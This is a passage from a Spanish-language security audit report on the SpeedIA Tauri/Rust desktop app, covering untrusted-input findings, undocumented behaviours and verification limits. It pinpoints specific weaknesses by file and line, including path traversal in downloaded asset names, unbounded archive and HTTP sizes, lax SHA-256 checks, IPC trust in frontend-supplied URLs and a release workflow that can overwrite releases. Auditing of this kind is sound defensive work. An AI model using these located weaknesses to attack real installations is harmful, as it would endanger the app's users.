| 8 | **Entradas no confiables** (GGUF, perfiles importados, respuestas de red y journal validados) | **Se incumple** | *(GGUF queda para pasada 3; `extra_args` y `restore.json` ya se evaluaron en `H-01` y `H-07`.)* En el alcance de pasada 2: `asset.name` de GitHub/IPC no se sanea contra *path traversal* (`H2-01`); archivos `.zip`/`.tar.gz` y respuestas HTTP carecen de límites de tamaño/entradas y aplican permisos Unix sin máscara (`H2-04`); `parse_sha256_digest` silencia formatos inválidos y `expected_size == 0` omite validación (`H2-01`, `H2-06`); comandos IPC no validan rutas/UNC/opciones (`H2-02`, `H2-08`); perfiles y JSON locales se leen sin cota de tamaño y sin validar `id`/`bench_cache.json`/`engine.json` (`H2-08`). *(Positivo: el renderizado en `ui/` escapa toda entrada no confiable vía React.)* |

---

## 5. Qué hace el código que `CONTEXTO_AUDITORIA_SpeedIA.md` no menciona

*(Solo comportamientos nuevos respecto a la lista de 12 puntos ya documentada en la pasada 1.)*

1. **Descarga automática y silenciosa de archivos compañeros CUDA (`cudart-llama-...`):** `download.rs:269, 476-488, 660-670` descarga y extrae un segundo archivo comprimido (~400+ MiB) junto con los binarios CUDA sin mencionarse en el documento de contexto, sin mostrarse en la interfaz y descartando su SHA-256 sin guardarlo en `installed_engines.json`.
2. **Casilla de aceptación pre-marcada en Modo Simple sin mostrar SHA-256:** `SimpleModePanel.tsx:121` inicia la aceptación de descarga en `true` y omite la visualización del hash SHA-256, divergiendo tanto de `EnginePanel.tsx` como de lo descrito en las secciones 6 y 7 del documento.
3. **Confianza en un objeto `ReleaseAssetOption` completo devuelto por el frontend vía IPC:** `src-tauri/src/lib.rs:694-710` recibe la URL remota, el nombre del archivo, el tamaño, el SHA-256 y la bandera de aceptación desde el WebView en lugar de resolver el release desde el backend.
4. **Permisos Tauri amplios (`core:default`, `dialog:default`) y presencia transitiva de `tauri-plugin-fs`:** `capabilities/default.json:6` habilita 9 plugins internos de Tauri y `dialog:allow-message` más allá de lo que consume el frontend; además, `tauri-plugin-dialog 2.9.0` compila `tauri-plugin-fs 2.8.0` como dependencia transitiva (aunque sin registrarlo en `tauri::Builder`).
5. **Dependencias `MPL-2.0` compiladas en los ejecutables sin avisos de terceros:** 5 crates `MPL-2.0` (`option-ext`, `cssparser`, `cssparser-macros`, `dtoa-short`, `selectors`) se enlazan en `speedia.exe` y los instaladores/ZIP solo distribuyen el `LICENSE` de SpeedIA.
6. **Uso de `rustls::crypto::ring` (deprecado en `rustls 0.23.48`) y `system-proxy` en `reqwest`:** `Cargo.toml:21-22` habilita la detección de proxy del sistema para descargas y `download.rs:33-34` instala el proveedor `ring` con `#[allow(deprecated)]`.
7. **Publicación manual por `workflow_dispatch` con `--clobber` sobre el commit de la rama actual:** `.github/workflows/release.yml:7-13, 22, 91-96` permite sobrescribir una release existente sin hacer checkout del tag especificado ni comprobar coincidencia con `tauri.conf.json`.
8. **Escritura al portapapeles (`navigator.clipboard.writeText`) y modo vista previa sin Tauri:** Implementados en `SimpleModePanel.tsx:195`, `AdvancedParamsPanel.tsx:142` y `App.tsx:313-318`.

---

## 6. Limitaciones de verificación en esta pasada

- No se modificó ningún archivo del código fuente ni de configuración del repositorio; solo se generó este informe en `docs/audit/AUDITORIA_pasada_2.md`.
- **`cargo audit` y `cargo deny` no estaban instalados** en el entorno de auditoría (no se instalaron herramientas globales para no alterar el entorno). Se ejecutó `npm audit` en `ui/`, se extrajo el grafo exacto de dependencias y licencias con `cargo metadata --locked --format-version 1` y `cargo tree`, y se contrastaron manualmente los crates de seguridad críticos contra avisos públicos RustSec/CVE. No puede descartarse al 100 % la existencia de avisos menores o *yanked crates* adicionales en alguna de las 493 dependencias transitivas que solo una ejecución automatizada de `cargo audit` contra la base de datos RustSec local verificaría exhaustivamente.
- El comportamiento de permisos Unix (`apply_unix_permissions` y `umask` en `/tmp/speedia`) y la omisión de symlinks en `.tar.gz` de Linux/macOS se verificaron por inspección estática del código Rust y de las definiciones de las crates bloqueadas (`reqwest 0.13.5`, `zip 9.9.0`, `tauri 2.13.0`, `tauri-plugin-dialog 2.9.0`), ya que el entorno de auditoría es Windows.
